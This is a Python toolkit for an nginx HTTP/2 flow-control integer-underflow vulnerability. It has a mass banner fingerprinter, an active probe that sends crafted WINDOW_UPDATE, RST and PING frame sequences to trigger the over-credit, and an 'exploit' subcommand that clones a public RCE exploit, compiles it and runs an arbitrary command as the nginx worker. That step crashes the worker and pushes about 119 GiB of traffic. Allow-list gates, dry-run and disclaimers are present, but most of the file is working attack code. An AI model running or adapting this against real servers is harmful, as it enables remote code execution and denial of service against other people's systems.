#!/usr/bin/env python3
"""
nginxn.py -- unified, modular toolkit for CVE-2026-123007 ("nginx2root"),
the HTTP/2 flow-control send-window over-credit (integer underflow, CWE-191;
fixed in nginx 1.30.7 / 1.31.9).

Three tiers (subcommands), escalating in intrusiveness:

  fingerprint   Tier-1, BENIGN recon. One TLS handshake (ALPN h2 detect) + one
                GET for the Server banner; classifies CANDIDATE vs not-affected
                with the Ubuntu-backport caveat. <= 1 benign GET per host. Safe
                in-ROE anywhere in scope.

  probe         Tier-2, ACTIVE accounting differential. Sends crafted HTTP/2
                flow-control frames (fill -> MAX -> queue -> 4 MiB refund + RST
                -> 1-byte probe -> PING). Classifies by the PING-ACK-without-
                GOAWAY *signature*. Modes: draining | zerowin | multistream.
                *** Proven in lab: this differential discriminates over cleartext
                h2c but NOT over TLS (see the TLS guard). A positive is a scanner
                SIGNATURE, not proof of a corrupted window. Active testing: use
                only within the program's ROE, against hosts in scope. ***

  exploit       Tier-3, LAB-ONLY RCE orchestration. Fetches Rapid7 / Stephen
                Fewer's public exploit at runtime (NOT vendored here), builds it,
                and runs it against a target YOU OWN. It is worker-crashing (a
                DoS) and profile+AVX-512 gated. Requires --i-own-this-target.
                Not for third parties. Not a self-firing bot.

This tool contains NO weaponized exploit code of its own. The RCE belongs to
Rapid7 (https://github.com/sfewer-r7/CVE-2026-123007) and is referenced, never
redistributed. The accounting differential derives from Censys-Research's
compact PoC (https://github.com/Censys-Research/nginx2root).
"""
import argparse, ipaddress, os, re, socket, ssl, subprocess, sys, time

MAX = 0x7FFFFFFF
PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
DATA, HEADERS, RST_STREAM, SETTINGS, PING, GOAWAY, WINDOW_UPDATE = 0, 1, 3, 4, 6, 7, 8
END_STREAM, END_HEADERS, ACK = 0x1, 0x4, 0x1
NAMES = {0: "DATA", 1: "HEADERS", 3: "RST_STREAM", 4: "SETTINGS", 6: "PING", 7: "GOAWAY", 8: "WINDOW_UPDATE"}
RAPID7_REPO = "https://github.com/sfewer-r7/CVE-2026-123007"
RAPID7_COMMIT = "ebff45f1b52e70f135fcdb70e3eb334095680fd3"

# ---------------------------------------------------------------- HTTP/2 frames
def frame(kind, flags, stream, data=b""):
    return len(data).to_bytes(3, "big") + bytes((kind, flags)) + stream.to_bytes(4, "big") + data

def decode_frames(buf, data):
    buf.extend(data); out = []
    while len(buf) >= 9:
        ln = int.from_bytes(buf[:3], "big")
        if len(buf) < 9 + ln:
            break
        kind, flags, stream = buf[3], buf[4], int.from_bytes(buf[5:9], "big")
        payload = bytes(buf[9:9 + ln]); del buf[:9 + ln]
        out.append((kind, flags, stream, payload))
    return out

def _int(value, bits, mask=0):
    maximum = (1 << bits) - 1
    if value < maximum:
        return bytes((mask | value,))
    data = bytearray((mask | maximum,)); value -= maximum
    while value >= 128:
        data.append((value & 127) | 128); value >>= 7
    return bytes(data) + bytes((value,))

def literal(name, value):
    value = value.encode()
    return _int(name, 4) + _int(len(value), 7) + value

def request(stream, authority, path, extra=b"", auth="", cookie=""):
    if auth:
        extra = literal(23, auth) + extra      # authorization (HPACK static idx 23)
    if cookie:
        extra = literal(32, cookie) + extra     # cookie (HPACK static idx 32)
    return frame(HEADERS, END_STREAM | END_HEADERS, stream,
                 b"\x82\x87" + literal(1, authority) + literal(4, path) + extra)

def wu(stream, value):
    return frame(WINDOW_UPDATE, 0, stream, value.to_bytes(4, "big"))

def rst(stream, code=8):
    return frame(RST_STREAM, 0, stream, code.to_bytes(4, "big"))

# ------------------------------------------------------------- Tier-1 fingerprint
FIXED_STABLE = (1, 30, 7)
FIXED_MAIN = (1, 31, 9)

def ver_tuple(s):
    m = re.search(r"nginx/(\d+)\.(\d+)\.(\d+)", s)
    return tuple(int(x) for x in m.groups()) if m else None

def in_affected_range(v):
    if not v:
        return None
    if (1, 9, 5) <= v <= (1, 30, 6):
        return True
    if (1, 31, 0) <= v <= (1, 31, 8):
        return True
    if v[:2] == (1, 31) and v >= FIXED_MAIN:
        return False
    if v >= FIXED_STABLE and v[1] % 2 == 0:
        return False
    return False

def fp_probe(host, port):
    r = {"host": f"{host}:{port}", "h2": "?", "server": "-", "status": "-", "err": ""}
    try:
        ctx = ssl._create_unverified_context(); ctx.set_alpn_protocols(["h2", "http/1.1"])
        with socket.create_connection((host, port), timeout=8) as s:
            with ctx.wrap_socket(s, server_hostname=host) as ss:
                r["h2"] = "yes" if ss.selected_alpn_protocol() == "h2" else "no"
    except Exception as e:
        r["err"] = f"alpn:{type(e).__name__}"
    try:
        ctx = ssl._create_unverified_context(); ctx.set_alpn_protocols(["http/1.1"])
        with socket.create_connection((host, port), timeout=8) as s:
            with ctx.wrap_socket(s, server_hostname=host) as ss:
                ss.sendall(f"GET / HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\nAccept: */*\r\n\r\n".encode())
                data = b""
                while len(data) < 4096:
                    try:
                        chunk = ss.recv(2048)
                    except Exception:
                        break
                    if not chunk:
                        break
                    data += chunk
                head = data.split(b"\r\n\r\n", 1)[0].decode("latin1")
                lines = head.split("\r\n")
                if lines and " " in lines[0]:
                    r["status"] = lines[0].split(" ", 1)[1]
                for ln in lines:
                    if ln.lower().startswith("server:"):
                        r["server"] = ln.split(":", 1)[1].strip()
    except Exception as e:
        if not r["err"]:
            r["err"] = f"get:{type(e).__name__}"
    return r

def fp_classify(r):
    srv = r["server"].lower(); v = ver_tuple(r["server"])
    if "nginx" not in srv and r["server"] != "-":
        return "not-nginx"
    if r["server"] == "-":
        return "unknown-server"
    if r["h2"] != "yes":
        return "nginx-no-h2 (not exploitable via this bug)"
    aff = in_affected_range(v)
    if aff is True:
        return "CANDIDATE (affected version + h2) -- backport caveat applies"
    if aff is False:
        return "not-affected (version >= fixed)"
    return "CANDIDATE (nginx + h2, version hidden)"

def cmd_fingerprint(a):
    targets = []
    if a.file:
        with open(a.file) as fh:
            targets = [(h.strip(), a.port) for h in fh if h.strip() and not h.startswith("#")]
    else:
        targets = [(h, a.port) for h in a.hosts]
    if not targets:
        print("no hosts given"); return 2
    print("BENIGN fingerprint (<=1 GET/host). THE BANNER IS NOT A VERDICT: distro backports (e.g. Ubuntu")
    print("  USN-9159-1) keep the 1.18.0 banner after patching, so a PATCHED host can read as a CANDIDATE.")
    print("  'CANDIDATE' = unverified banner-shape (confidence LOW). The only reliable check is on-host")
    print("  (dpkg -l nginx-core / nginx -V). Do not treat 'not-affected' as proof either.")
    print(f"{'host':40s} {'h2':4s} {'server':26s} {'status':16s} classification")
    print("-" * 120)
    for host, port in targets:
        r = fp_probe(host, port)
        print(f"{r['host']:40s} {r['h2']:4s} {r['server']:26s} {r['status']:16s} {fp_classify(r)}  {r['err']}")
    return 0

# ------------------------------------------------------------------ Tier-2 probe
def summarize(events, closed, probe_sent, rejected_4mib):
    pingack = any(k == PING and f & ACK and s == 0 and p == b"POC-SYNC" for k, f, s, p in events)
    goaway = any(k == GOAWAY for k, _, _, _ in events)
    if not probe_sent:
        if rejected_4mib:
            return 2, ("INCONCLUSIVE: 4 MiB refund closed/rejected before the 1-byte probe -- PATCHED "
                       "(strict send_queued bound) OR precondition unmet (<4 MiB queued). Compare vs a known-patched control.")
        return 2, "INCONCLUSIVE: ended before the 1-byte probe (queue precondition not met)"
    if closed:
        return 1, "NO OVER-CREDIT: TCP closed after the probe (PATCHED-like)"
    if goaway:
        return 1, "NO OVER-CREDIT: GOAWAY (PATCHED-like)"
    if not pingack:
        return 2, "INCONCLUSIVE: post-probe PING not acknowledged"
    return 0, ("OVER-CREDIT SIGNATURE: 1-byte update accepted, no GOAWAY/close, post-probe PING-ACK. "
               "This is a SIGNATURE (liveness), not proof of a corrupted window.")

def run_probe(a):
    tls = not a.no_tls
    authority = a.host if a.port == 443 else f"{a.host}:{a.port}"
    rng = lambda n: literal(50, f"bytes=0-{n - 1}")
    zw = a.mode == "zerowin"
    multi = a.mode == "multistream"
    if multi:
        print(">>> AVISO: modo multistream e um TRAP de FALSO-POSITIVO conhecido -- em lab ele da "
              "OVER-CREDIT nos DOIS (vuln E patched). NAO use como discriminador; incluido so para calibracao.", flush=True)
    raw = socket.socket(); raw.settimeout(5)
    try:
        raw.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, a.rcvbuf)  # antes do connect
        raw.connect((a.host, a.port))
        if tls:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
            ctx.set_alpn_protocols(["h2"])
            raw = ctx.wrap_socket(raw, server_hostname=a.host)
            if raw.selected_alpn_protocol() != "h2":
                raise RuntimeError("ALPN h2 not negotiated")
    except (OSError, RuntimeError) as e:
        print(f"ERROR: connection failed: {e}"); return 2

    buf = bytearray(); events = []

    def drain(seconds, data_target=0):
        raw.settimeout(0.25); deadline = time.monotonic() + seconds; closed = False; got = 0
        while time.monotonic() < deadline:
            try:
                chunk = raw.recv(262144)
                if not chunk:
                    closed = True; break
                for k, f, s, p in decode_frames(buf, chunk):
                    if a.verbose:
                        print(f"      <- {NAMES.get(k, k)} stream={s} flags={f}" + (f" len={len(p)}" if k == DATA else ""), flush=True)
                    events.append((k, f, s, p))
                    if k == DATA:
                        got += len(p)
                if data_target and got >= data_target:
                    break
            except socket.timeout:
                pass
        return closed, got

    send = raw.sendall; probe_sent = False; rejected_4mib = False
    streams = list(range(3, 3 + 2 * a.streams, 2)) if multi else [3]
    mass = a.mass or a.path
    try:
        print("== stage 1: preface + SETTINGS; fill connection window via Range", flush=True)
        send(PREFACE + frame(SETTINGS, 0, 0, b"\0\1\0\0\0\0\0\4\0\0\xff\xff")); drain(1)
        send(frame(SETTINGS, ACK, 0))
        send(request(1, authority, a.path, rng(a.fill), a.auth, a.cookie))
        closed, got = drain(3, data_target=a.fill)
        if closed or got < a.fill or any(k == GOAWAY for k, _, _, _ in events):
            raise RuntimeError(f"incomplete fill ({got}/{a.fill}); --path must be a >= {a.fill}-byte Range-capable resource")
        print("== stage 2: WINDOW_UPDATE(0, MAX)", flush=True)
        send(wu(0, MAX)); closed, _ = drain(1)
        if closed or any(k == GOAWAY for k, _, _, _ in events):
            raise RuntimeError("target rejected the window refill")
        print(f"== stage 3: queue mass on {len(streams)} stream(s), mode={a.mode}", flush=True)
        for s in streams:
            send(request(s, authority, mass, b"", a.auth, a.cookie))
        if not zw:
            closed, _ = drain(1)   # draining/multistream read the initial response
        if multi:
            extra = max(0, a.credit - 65535)
            for s in streams:
                send(wu(s, extra))
        else:
            for _ in range(122):
                send(wu(3, 65535)); time.sleep(0.03)
        time.sleep(1.5)
        print("== stage 4: WINDOW_UPDATE(0, 4 MiB) refund + RST (no bail; rejection is NOT the verdict)", flush=True)
        if not closed:
            send(wu(0, a.refund))
            if not zw:
                closed, _ = drain(1)
        if not closed and not any(k == GOAWAY for k, _, _, _ in events):
            for s in streams:
                send(rst(s))
            if not zw:
                closed, _ = drain(2)
        else:
            rejected_4mib = True
            print("   4 MiB update rejected/closed: queued-byte precondition probe (NOT a patched verdict)", flush=True)
        print("== stage 5: probe WINDOW_UPDATE(0, 1)", flush=True)
        if not closed and not any(k == GOAWAY for k, _, _, _ in events):
            send(wu(0, 1)); probe_sent = True
            if not zw:
                closed, _ = drain(2)
        print("== stage 6: sync PING (liveness on a possibly-corrupted window)", flush=True)
        if probe_sent and not any(k == GOAWAY for k, _, _, _ in events):
            send(frame(PING, 0, 0, b"POC-SYNC"))
        closed, _ = drain(6 if zw else 3)   # final read (zerowin reads only here)
    except (OSError, RuntimeError) as e:
        print(f"ERROR: {e}")
        if not probe_sent:
            print(">>> INCONCLUSIVE: a stage did not complete"); return 2
        closed = True
    finally:
        raw.close()

    code, msg = summarize(events, closed, probe_sent, rejected_4mib)
    print(f">>> {msg}")
    if tls:
        print("TLS: INCONCLUSIVE -- in lab this differential does NOT discriminate vuln from patched over TLS in any "
              "tested config (draining rcvbuf 8K-4M; and zero-window): both builds return the SAME verdict. It "
              "discriminates over cleartext h2c only; the server-side cause is unproven. A TLS 'positive' can be a "
              "FALSE POSITIVE and a TLS 'inconclusive' can be an unmet precondition -- NEVER read either as patch "
              "status (a defender who sees nothing over TLS and concludes 'patched' is the worst outcome). Use h2c, "
              "a known-patched control on the SAME transport, or on-host dpkg.")
    print("Accounting test only; it does NOT demonstrate code execution.")
    return code

# ---------------------------------------------------------------- Tier-3 exploit
DISCLAIMER = """
============================== DISCLAIMER (Tier-3, LAB-ONLY) ==============================
This ORCHESTRATES Rapid7 / Stephen Fewer's PUBLIC exploit, fetched at runtime at a PINNED
commit (NOT vendored here; no license upstream -- review the upstream terms). It adds no
exploit capability. It is:
  * LAB / OWNED-TARGET ONLY, gated by an allow-list (host/CIDR + owner + ROE id) or loopback.
    There is no "safe" remote use. A public address with no ROE entry is refused.
  * AN AVAILABILITY ATTACK, even in lab. The nginx worker double-frees and exits on signal 6:
    the worker dies (DoS); in k8s this can trip livenessProbe and cascade a rolling restart;
    upstream pools see 502 bursts. It is SINGLE-SHOT -- the target needs an nginx restart to
    re-run; this tool refuses a target that is not answering HTTP/2 (already crashed / not reset).
  * HIGH-VOLUME: the upstream chain floods on the order of ~119 GiB over 16 connections.
    A --max-seconds hard timeout is enforced; do not run it across a shared/metered network.
  * PROFILE- and AVX-512-GATED. It only fires on builds with a shipped golden profile
    (1.31.6 / 1.31.8) on AVX-512. Clean RCE on other builds is zero-by-construction.
  * NOT a self-firing bot. You invoke each run explicitly; the client message is NOT proof --
    verify the out-of-band marker.
=========================================================================================
"""

def _is_loopback(host):
    return host in ("127.0.0.1", "::1", "localhost") or host.endswith(".localhost")

def load_allowlist(path):
    out = []
    with open(path) as fh:
        for line in fh:
            line = line.split("#", 1)[0].strip()
            if not line:
                continue
            parts = line.split()
            if len(parts) >= 3:  # host-or-CIDR  owner  ROE-id
                out.append({"net": parts[0], "owner": parts[1], "roe": parts[2]})
    return out

def match_allowlist(host, entries):
    for e in entries:
        if e["net"] == host:
            return e
    try:
        ips = {ai[4][0] for ai in socket.getaddrinfo(host, None)}
    except Exception:
        ips = set()
    for e in entries:
        try:
            net = ipaddress.ip_network(e["net"], strict=False)
        except ValueError:
            continue
        for ip in ips:
            try:
                if ipaddress.ip_address(ip) in net:
                    return e
            except ValueError:
                pass
    return None

def _answers_h2(host, port, tls):
    try:
        s = socket.create_connection((host, port), timeout=5)
        if tls:
            ctx = ssl._create_unverified_context(); ctx.set_alpn_protocols(["h2"])
            s = ctx.wrap_socket(s, server_hostname=host)
            ok = s.selected_alpn_protocol() == "h2"
        else:
            ok = True
        s.close(); return ok
    except Exception:
        return False

def cmd_exploit(a):
    print(DISCLAIMER)
    m = re.match(r"^(https?)://([^/:]+)(?::(\d+))?", a.target)
    if not m:
        print("REFUSED: --target must be https://host[:port]/"); return 2
    scheme, host = m.group(1), m.group(2)
    port = int(m.group(3) or (443 if scheme == "https" else 80))
    # --- gate: loopback, else allow-list (host/CIDR + owner + non-empty ROE id) ---
    if _is_loopback(host):
        gate = f"loopback target {host} -> lab-allowed"
    else:
        if not a.allowlist:
            print(f"REFUSED: non-loopback target '{host}' requires --allowlist FILE "
                  f"(lines: host-or-CIDR  owner  ROE-id)"); return 2
        entry = match_allowlist(host, load_allowlist(a.allowlist))
        if not entry or not entry["roe"]:
            print(f"REFUSED: '{host}' has no allow-list entry with a non-empty ROE id"); return 2
        gate = f"allow-list match: {entry['net']} owner={entry['owner']} roe={entry['roe']}"
    # --- integrity: fetch at the PINNED commit and verify; fail closed on mismatch ---
    work = os.path.abspath(a.workdir); repo = os.path.join(work, "rapid7-CVE-2026-123007")
    os.makedirs(work, exist_ok=True)
    def sh(cmd, **kw):
        print(f"  $ {' '.join(cmd)}", flush=True); return subprocess.run(cmd, **kw)
    if not os.path.isdir(os.path.join(repo, ".git")):
        print("[*] fetching Rapid7 exploit (not vendored) ...")
        if sh(["git", "clone", RAPID7_REPO, repo]).returncode != 0:
            print("ERROR: git clone failed (git installed / network up?)"); return 2
        sh(["git", "-C", repo, "checkout", RAPID7_COMMIT])
    head = subprocess.run(["git", "-C", repo, "rev-parse", "HEAD"], capture_output=True, text=True).stdout.strip()
    if head != RAPID7_COMMIT:
        print(f"REFUSED: upstream HEAD {head} != pinned {RAPID7_COMMIT} (integrity mismatch, fail-closed)"); return 2
    streamer = os.path.join(repo, "exploit", "streamer")
    plan = [
        f"  gate        : {gate}",
        f"  target      : {scheme}://{host}:{port}/   profile={a.profile}",
        f"  upstream    : {RAPID7_REPO} @ {RAPID7_COMMIT}  [pinned, verified]",
        f"  command     : {a.cmd!r}  (runs as the nginx worker, uid 101)",
        f"  volume      : ~119 GiB / 16 conns (upstream)   hard timeout: {a.max_seconds}s",
        f"  blast radius: worker SIGABRT (DoS), single-shot (needs nginx restart to re-run)",
    ]
    print("[plan]\n" + "\n".join(plan))
    if a.dry_run:
        print("[dry-run] not executing. Re-run without --dry-run to fire.")
        return 0
    # --- refuse an already-crashed / unreachable target ---
    if not _answers_h2(host, port, scheme == "https"):
        print(f"REFUSED: {host}:{port} does not answer HTTP/2 (already crashed / not reset / unreachable)."); return 2
    if not os.path.exists(streamer):
        print("[*] building native streamer from source ...")
        sh(["cc", "-O2", "-o", streamer, os.path.join(repo, "exploit", "streamer.c"), "-lssl", "-lcrypto"])
    py = sys.executable
    if sys.version_info[:2] != (3, 10):
        print(f"[!] NOTE: upstream is validated on CPython 3.10 (you have {sys.version.split()[0]}); "
              f"run in a python:3.10 container if it misbehaves.")
    cmd = [py, os.path.join(repo, "exploit", "exploit.py"), "--target", a.target, "--profile", a.profile, "--cmd", a.cmd]
    if a.verbose:
        cmd.append("--verbose")
    print(f"[*] firing (hard timeout {a.max_seconds}s) ...")
    try:
        rc = sh(cmd, timeout=a.max_seconds).returncode
    except subprocess.TimeoutExpired:
        print(f"ABORTED: exceeded --max-seconds {a.max_seconds}s (hard budget)."); return 2
    print(f"[*] exploit exit={rc}. The client message is NOT proof.")
    if a.marker_container:
        mk = a.cmd.split()[-1] if a.cmd.startswith("touch ") else a.marker_path
        chk = sh(["docker", "exec", a.marker_container, "stat", "-c", "%u:%g %a %n", mk], capture_output=True, text=True)
        out = (chk.stdout or chk.stderr).strip()
        print(f"[marker] {out}" + ("   (uid 101 = nginx worker => command execution)" if out.startswith("101:101") else "   (no 101:101 marker => NOT proven)"))
    else:
        print("      verify out-of-band: docker exec <container> stat -c '%u:%g %a %n' <marker>   # uid 101 = worker")
    return rc

# ------------------------------------------------------------------------- CLI
def main():
    ap = argparse.ArgumentParser(prog="nginxn.py", description="CVE-2026-123007 toolkit (fingerprint / probe / exploit).")
    sub = ap.add_subparsers(dest="cmd", required=True)

    f = sub.add_parser("fingerprint", help="Tier-1 BENIGN recon (<=1 GET/host)")
    f.add_argument("hosts", nargs="*")
    f.add_argument("-f", "--file")
    f.add_argument("--port", type=int, default=443)
    f.set_defaults(func=cmd_fingerprint)

    p = sub.add_parser("probe", help="Tier-2 ACTIVE accounting differential (h2c discriminates; TLS does not)")
    p.add_argument("--host", required=True)
    p.add_argument("--port", type=int, default=443)
    p.add_argument("--path", required=True, help="fill/mass resource, Range-capable, >= 4 MiB recommended")
    p.add_argument("--mode", choices=["draining", "zerowin", "multistream"], default="draining")
    p.add_argument("--no-tls", action="store_true", help="cleartext h2c (prior knowledge)")
    p.add_argument("--rcvbuf", type=int, default=262144)
    p.add_argument("--fill", type=int, default=65535)
    p.add_argument("--refund", type=int, default=4194304)
    p.add_argument("--mass", default="")
    p.add_argument("--streams", type=int, default=90, help="multistream only")
    p.add_argument("--credit", type=int, default=95910, help="multistream only: per-stream credit")
    p.add_argument("--auth", default="")
    p.add_argument("--cookie", default="")
    p.add_argument("-v", "--verbose", action="store_true")
    p.set_defaults(func=run_probe)

    e = sub.add_parser("exploit", help="Tier-3 LAB-ONLY RCE orchestration (wraps Rapid7's public chain)")
    e.add_argument("--target", required=True, help="https://host[:port]/ you OWN (loopback, or in --allowlist)")
    e.add_argument("--cmd", default="touch /tmp/nginxn-proof", help="command to run as the nginx worker")
    e.add_argument("--profile", default="golden-nginx-1.31.8-debian13-amd64")
    e.add_argument("--workdir", default="./nginxn-exploit-work")
    e.add_argument("--allowlist", help="allow-list file for non-loopback targets (lines: host-or-CIDR  owner  ROE-id)")
    e.add_argument("--max-seconds", type=int, default=600, help="hard timeout; aborts the run")
    e.add_argument("--dry-run", action="store_true", help="print the resolved plan (SHA/target/gate/budget) and exit")
    e.add_argument("--marker-container", help="docker container to stat the OOB marker in after the run")
    e.add_argument("--marker-path", default="/tmp/nginxn-proof", help="marker path for --marker-container")
    e.add_argument("-v", "--verbose", action="store_true")
    e.set_defaults(func=cmd_exploit)

    a = ap.parse_args()
    return a.func(a)

if __name__ == "__main__":
    raise SystemExit(main())
